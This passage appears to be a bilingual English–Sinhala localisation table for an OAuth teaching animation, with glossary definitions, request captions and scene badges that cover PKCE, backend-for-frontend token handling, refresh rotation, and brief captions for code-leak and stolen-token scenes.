| Redirect URI                 | Where the authorization server sends the browser back; it must match exactly.                                   | Authorization server එක browser එක ආපහු යවන තැන; ඒක හරියටම ගැළපෙන්න ඕනේ.                                             |
| State                        | A one-time random value the client sends and checks on the way back.                                            | Client එක යවලා ආපහු එද්දී check කරන, එක පාරක් විතරක් පාවිච්චි කරන random value එකක්.                                        |
| Consent                      | You allowing an app the scopes it asked for.                                                                    | App එකක් ඉල්ලපු scopes වලට ඔයා ඉඩ දෙන එක.                                                                            |
| Authorization code           | A short-lived, single-use value in the redirect, swapped for tokens.                                            | Redirect එකේ එන, කෙටි කාලෙකට, එක පාරක් විතරක් වලංගු value එකක්; tokens වලට මාරු කරනවා.                                   |
| CSRF (in OAuth)              | An attacker feeding their own code into your session; state or PKCE prevents it.                                | Attacker කෙනෙක් තමන්ගේ code එක ඔයාගේ session එකට දාන එක; state නැත්නම් PKCE ඒක වළක්වනවා.                               |
| Token endpoint               | The authorization server’s URL (/token) that gives out tokens.                                                  | Tokens දෙන authorization server එකේ URL එක (/token).                                                              |
| Access token                 | A short-lived pass the client shows the API on each call.                                                       | Client එක හැම call එකකදීම API එකට පෙන්නන, කෙටි කාලෙකට වලංගු pass එකක්.                                                 |
| Refresh token                | A longer-lived token used only at /token, to get new access tokens.                                             | අලුත් access tokens ගන්න /token එකේ විතරක් පාවිච්චි කරන, වැඩි කාලයක් වලංගු token එකක්.                                        |
| Public client                | A client that can’t keep a secret, such as code running in a browser.                                           | Secret එකක් තියාගන්න බැරි client එකක්, browser එකේ run වෙන code වගේ.                                                   |
| Confidential client          | A client on a server, which can keep a secret and authenticate itself.                                          | Secret එකක් තියාගෙන තමන්ව authenticate කරන්න පුළුවන්, server එකක තියෙන client එකක්.                                        |
| Bearer token                 | A token anyone holding it can use, sent as Authorization: Bearer.                                               | ඒක අතේ තියෙන ඕනම කෙනෙක්ට පාවිච්චි කරන්න පුළුවන් token එකක්, Authorization: Bearer විදිහට යවනවා.                               |
| Audience                     | The API a token is meant for; other APIs must refuse it.                                                        | Token එකක් හදලා තියෙන්නේ මොන API එකටද කියන එක; වෙන APIs ඒක ප්‍රතික්ෂේප කරන්න ඕනේ.                                         |
| Backend for Frontend (OAuth) | A server that is the OAuth client for a browser app, keeps the tokens and forwards its API calls.               | Browser app එකක OAuth client එක වෙලා, tokens තියාගෙන, ඒකේ API calls forward කරන server එකක්.                        |
| Token-mediating backend      | A server that gets the tokens but hands the access token to the browser.                                        | Tokens අරගෙන access token එක browser එකට දෙන server එකක්.                                                          |
| HttpOnly cookie              | A cookie the browser sends but no script on the page can read.                                                  | Browser එක යවන, හැබැයි page එකේ කිසිම script එකකට කියවන්න බැරි cookie එකක්.                                              |
| Token expiry                 | The time after which a token stops working (expires_in, in seconds).                                            | Token එකක් වැඩ නොකර නවතින වෙලාව (expires_in, තත්පර වලින්).                                                             |
| Refresh token rotation       | A new refresh token on each refresh, the old one used up.                                                       | හැම refresh එකකදීම අලුත් refresh token එකක්, පරණ එක ඉවරයි.                                                             |
| Implicit grant               | An old flow that put the access token in the redirect URL; removed in OAuth 2.1.                                | Access token එක redirect URL එකේ දාපු පරණ flow එකක්; OAuth 2.1 එකෙන් අයින් කළා.                                        |
| Password grant               | An old flow where the app took your password; MUST NOT be used.                                                 | App එක ඔයාගේ password එක ගත්ත පරණ flow එකක්; පාවිච්චි කරන්නම එපා (MUST NOT).                                            |

## Message captions

| Message             | English                                        | සිංහල                                          |
| ------------------- | ---------------------------------------------- | --------------------------------------------- |
| orders-no-token     | GET /orders, with no token                     | GET /orders, token එකක් නැතුව                   |
| 401-no-token        | 401: no token                                  | 401: token එකක් නැහැ                           |
| authorize-request   | GET /authorize, with the code_challenge        | GET /authorize, code_challenge එක්ක            |
| login-page          | The login and consent page                     | Login සහ consent page එක                      |
| login-allow         | You log in and allow orders:read               | ඔයා login වෙලා orders:read ට ඉඩ දෙනවා         |
| redirect-code       | 302 back to /callback, with the code and state | 302 ආපහු /callback එකට, code එකයි state එකයි එක්ක |
| token-request       | POST /token, with the code and code_verifier   | POST /token, code එකයි code_verifier එකයි එක්ක   |
| token-response      | An access token and a refresh token            | Access token එකක් සහ refresh token එකක්         |
| orders-bearer       | GET /orders, with the Bearer token             | GET /orders, Bearer token එක එක්ක              |
| orders-200          | Your orders                                    | ඔයාගේ orders                                  |
| bff-login           | GET /bff/login                                 | GET /bff/login                                |
| bff-token-request   | POST /token, with the BFF’s secret and PKCE    | POST /token, BFF එකේ secret එකයි PKCE එකයි එක්ක  |
| bff-token-response  | The tokens, kept by the BFF                    | Tokens, BFF එක ළඟ තියාගන්නවා                    |
| set-cookie          | Set-Cookie: an HttpOnly session cookie         | Set-Cookie: HttpOnly session cookie එකක්       |
| bff-orders          | GET /bff/orders, with the cookie               | GET /bff/orders, cookie එක එක්ක                |
| bff-orders-bearer   | GET /orders, with the access token             | GET /orders, access token එක එක්ක              |
| orders-200-bff      | Your orders, without any token                 | ඔයාගේ orders, කිසිම token එකක් නැතුව              |
| 401-expired         | 401: invalid_token (expired)                   | 401: invalid_token (expire වෙලා)              |
| refresh-request     | POST /token, with the refresh token            | POST /token, refresh token එක එක්ක             |
| refresh-response    | A new access token and a new refresh token     | අලුත් access token එකක් සහ අලුත් refresh token එකක් |
| bff-orders-new      | GET /orders, with the new access token         | GET /orders, අලුත් access token එක එක්ක          |
| code-leaked         | The code leaks from the URL                    | URL එකෙන් code එක leak වෙනවා                   |
| stolen-code-request | POST /token, with no code_verifier             | POST /token, code_verifier එකක් නැතුව           |
| invalid-grant       | 400: invalid_grant                             | 400: invalid_grant                            |
| exfiltrate          | The tokens, sent to the attacker               | Tokens, attacker ට යවනවා                      |
| stolen-bearer       | GET /orders, with the stolen token             | GET /orders, හොරකම් කරපු token එක එක්ක           |

## Scene badges

`{count}` is replaced by a number in the scene.

| Badge           | English                          | සිංහල                            |
| --------------- | -------------------------------- | ------------------------------- |
| no-token        | 401 · no token                   | 401 · token එකක් නැහැ            |
| role-client     | client · wants orders:read       | client · orders:read ඕනේ        |
| role-as         | authorization server             | authorization server            |
| role-rs         | resource server · your orders    | resource server · ඔයාගේ orders  |
| pkce-made       | verifier kept · challenge sent   | verifier ළඟ · challenge ගියා     |
| redirect-ok     | redirect_uri exact match ✓       | redirect_uri හරියටම ✓            |
| challenge-saved | code_challenge saved (S256)      | code_challenge තියාගත්තා          |
| consent         | login ✓ · allow orders:read      | login ✓ · orders:read ට ඉඩ      |
| state-ok        | state matches ✓                  | state ගැළපෙනවා ✓                |
| code-once       | code · one use, short-lived      | code · එක පාරයි, කෙටි කාලයයි       |
| pkce-ok         | SHA-256(verifier) = challenge ✓  | SHA-256(verifier) = challenge ✓ |
| tokens          | access 10 min · refresh 8 h      | access මි. 10 · refresh පැ. 8    |
| scope-ok        | orders:read · audience ✓         | orders:read · audience ✓        |
| tokens-kept     | tokens kept here                 | tokens මෙතන තියාගන්නවා            |
| cookie-only     | only an HttpOnly cookie          | HttpOnly cookie එකක් විතරයි        |
| expired         | 401 · invalid_token (expired)    | 401 · invalid_token (expire)    |
| rotated         | rt_1 used up → rt_2 issued       | rt_1 ඉවරයි → rt_2 ආවා            |
| max-life        | refresh ends at 8 h, no later    | refresh පැය 8 න් ඉවරයි            |
| code-leaked     | code leaked                      | code එක leak වුණා                |
| no-verifier     | no code_verifier · invalid_grant | verifier නැහැ · invalid_grant   |
| xss-read        | script read localStorage         | script එක localStorage කියෙව්වා   |
| stolen-200      | stolen token · 200 OK            | හොර token · 200 OK              |
